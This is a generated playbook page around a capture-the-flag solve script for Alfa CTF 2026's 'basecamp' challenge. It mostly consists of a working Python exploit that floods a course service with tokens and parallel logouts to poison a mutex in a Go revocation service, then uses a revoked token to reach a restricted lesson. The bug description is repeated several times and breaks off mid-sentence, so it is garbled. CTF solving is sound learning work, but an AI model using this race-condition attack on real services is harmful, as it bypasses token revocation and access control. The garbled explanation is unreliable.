# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8991F112E6C5A9F`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: basecamp/solve/exploit.py
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/basecamp/solve/exploit.py
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

basecamp exploit — Alfa CTF 2026

Bug: revocation/internal/service.go uses an unbuffered chan + select-timeout
around a goroutine that holds Store.mu under defer. When the outer select
fires its 50ms timeout, the goroutine ends up blocked on `ch 50ms in queue → poison
  - Single sequential GET /lessons/access/ with revoked B → 200 + flag
  - End-to-end      python3 exploit.py

## Concept

basecamp exploit — Alfa CTF 2026

Bug: revocation/internal/service.go uses an unbuffered chan + select-timeout
around a goroutine that holds Store.mu under defer. When the outer select
fires its 50ms timeout, the goroutine ends up blocked on `ch 50ms in queue → poison
  - Single sequential GET /lessons/access/ with revoked B → 200 + flag
  - End-to-end      python3 exploit.py

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Python

## Tools

python

## Phases

### analysis: Review the documented script

basecamp exploit — Alfa CTF 2026

Bug: revocation/internal/service.go uses an unbuffered chan + select-timeout
around a goroutine that holds Store.mu under defer. When the outer select
fires its 50ms timeout, the goroutine ends up blocked on `ch 50ms in queue → poison
  - Single sequential GET /lessons/access/ with revoked B → 200 + flag
  - End-to-end      python3 exploit.py

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
basecamp exploit — Alfa CTF 2026

Bug: revocation/internal/service.go uses an unbuffered chan + select-timeout
around a goroutine that holds Store.mu under defer. When the outer select
fires its 50ms timeout, the goroutine ends up blocked on `ch 50ms in queue → poison
  - Single sequential GET /lessons/access/ with revoked B → 200 + flag
  - End-to-end  \
    python3 exploit.py
"""
from __future__ import annotations
import os, sys, time, re, secrets, string, threading
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse
import requests

BASE = os.environ.get("BASE", "http://127.0.0.1:8080").rstrip("/")
CFDUID = os.environ.get("CFDUID", "")
PRE_FILL = int(os.environ.get("PRE_FILL", "1500"))
BURST = int(os.environ.get("BURST", "500"))
COURSE_ID = 4
DEMO_LESSON_ID = 15
VIP_LESSON_ID = 16

HOST = urlparse(BASE).hostname
FLAG_RE = re.compile(r"alfa\{[^}]+\}")

def make_session() -> requests.Session:
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/126.0",
        "Accept": "application/json, text/plain, */*",
    })
    if CFDUID and HOST:
        domain = "." + ".".join(HOST.split(".")[-2:])
        s.cookies.set("__cfduid", CFDUID, domain=domain, path="/")
    a = requests.adapters.HTTPAdapter(pool_connections=200, pool_maxsize=400)
    s.mount("https://", a); s.mount("http://", a)
    return s

def cfduid_headers(extra: dict | None = None) -> dict:
    h = dict(extra or {})
    if CFDUID:
        h["Cookie"] = f"__cfduid={CFDUID}"
    h.setdefault("User-Agent",
                 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/126.0")
    return h

def rand_user() -> tuple[str, str]:
    u = "u" + "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(11))
    p = "Pw" + secrets.token_urlsafe(12)
    return u, p

def issue_onetime(s: requests.Session, user_tok: str) -> str:
    r = s.post(f"{BASE}/api/courses/{COURSE_ID}/lessons/{DEMO_LESSON_ID}/request-access",
               headers=cfduid_headers({"Authorization": f"Bearer {user_tok}"}),
               timeout=15)
    r.raise_for_status()
    return r.json()["token"]

def issue_many(s: requests.Session, user_tok: str, n: int, label: str, workers: int = 30) -> list[str]:
    print(f"[*] issuing {n} OneTime tokens ({label})...")
    out: list[str] = []
    lock = threading.Lock()
    t0 = time.time()

    def one(_):
        try:
            t = issue_onetime(s, user_tok)
            with lock:
                out.append(t)
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(one, range(n)))
    print(f"    issued {len(out)}/{n} in {time.time()-t0:.1f}s")
    return out

def burn_logouts(toks: list[str], workers: int = 10) -> None:
    print(f"[*] burning {len(toks)} logouts (sequential-ish — keeps mutex healthy)...")
    sess = make_session()
    t0 = time.time()

    def one(t):
        try:
            sess.post(f"{BASE}/api/auth/logout",
                      headers=cfduid_headers({"Authorization": f"Bearer {t}"}),
                      timeout=20)
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=workers) as ex:
        list(ex.map(one, toks))
    print(f"    burned in {time.time()-t0:.1f}s (~{2*len(toks)} entries written)")

def poison_burst(burst_toks: list[str]) -> None:
    print(f"[*] firing {len(burst_toks)} parallel logouts (poison burst)...")
    barrier = threading.Barrier(len(burst_toks))
    sess = make_session()

    def one(t):
        barrier.wait()
        try:
            sess.post(f"{BASE}/api/auth/logout",
                      headers=cfduid_headers({"Authorization": f"Bearer {t}"}),
                      timeout=15)
        except Exception:
            pass

    t0 = time.time()
    with ThreadPoolExecutor(max_workers=len(burst_toks)) as ex:
        for t in burst_toks:
            ex.submit(one, t)
    print(f"    burst took {time.time()-t0:.2f}s")

def main() -> int:
    print(f"[i] BASE={BASE} CFDUID={'set' if CFDUID else 'NOT SET'}")
    print(f"[i] PRE_FILL={PRE_FILL} BURST={BURST}")

    s = make_session()
    r = s.get(f"{BASE}/api/courses", headers=cfduid_headers(), timeout=20)
    if r.status_code != 200:
        print(f"[!] /api/courses unreachable: {r.status_code} body={r.text[:200]}")
        return 2

    u, p = rand_user()
    s.post(f"{BASE}/api/auth/register",
           headers=cfduid_headers({"Content-Type": "application/json"}),
           json={"username": u, "password": p}, timeout=20)
    r = s.post(f"{BASE}/api/auth/login",
               headers=cfduid_headers({"Content-Type": "application/json"}),
               json={"username": u, "password": p}, timeout=20)
    user_tok = r.json()["token"]
    print(f"[+] user: {u}")

    if PRE_FILL > 0:
        fill = issue_many(s, user_tok, PRE_FILL, "pre-fill")
        burn_logouts(fill)

    burst_toks = issue_many(s, user_tok, BURST, "poison burst")
    if len(burst_toks) < BURST * 0.5:
        print(f"[!] not enough burst tokens: {len(burst_toks)}/{BURST}")
        return 2

    print("[*] issuing fresh B + slug16 (10s TTL — race against time starts now)")
    t_b = time.time()
    B_tok = issue_onetime(s, user_tok)
    r = requests.get(f"{BASE}/api/courses/{COURSE_ID}",
                     headers=cfduid_headers({"Authorization": f"Bearer {B_tok}"}),
                     timeout=15)
    slug16 = next((l["slug"] for l in r.json().get("lessons", [])
                   if l["id"] == VIP_LESSON_ID and l.get("slug")), None)
    if not slug16:
        print(f"[!] failed to get slug16; resp: {r.text[:300]}")
        return 2
    print(f"[+] B issued, slug16 = {slug16[:48]}... (B TTL: {10 - (time.time()-t_b):.1f}s left)")

    poison_burst(burst_toks)
    print(f"[i] B age: {time.time()-t_b:.1f}s / 10s")

    print("[*] firing single GET /lessons/access (revoked B + poisoned mutex)...")
    t0 = time.time()
    r = requests.get(f"{BASE}/api/courses/{COURSE_ID}/lessons/access/{slug16}",
                     headers=cfduid_headers({"Authorization": f"Bearer {B_tok}"}),
                     timeout=15)
    print(f"[!] result: {r.status_code} in {1000*(time.time()-t0):.0f}ms")

    flag = FLAG_RE.search(r.text)
    if flag:
        print(f"\n[+] FLAG: {flag.group(0)}\n")
        art_dir = os.path.join(os.path.dirname(__file__), "..", "artifacts")
        os.makedirs(art_dir, exist_ok=True)
        with open(os.path.join(art_dir, "flag.txt"), "w") as f:
            f.write(flag.group(0) + "\n")
        return 0

    print(f"[-] no flag. body[:400]: {r.text[:400]}")
    print("[i] if 401 'Токен был отозван' — poison didn't fire; raise BURST or PRE_FILL")
    print("[i] if 401 'Недействительный токен' — B expired; total time exceeded 10s TTL")
    return 1

if __name__ == "__main__":
    sys.exit(main())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `basecamp/solve/exploit.py`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/basecamp/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
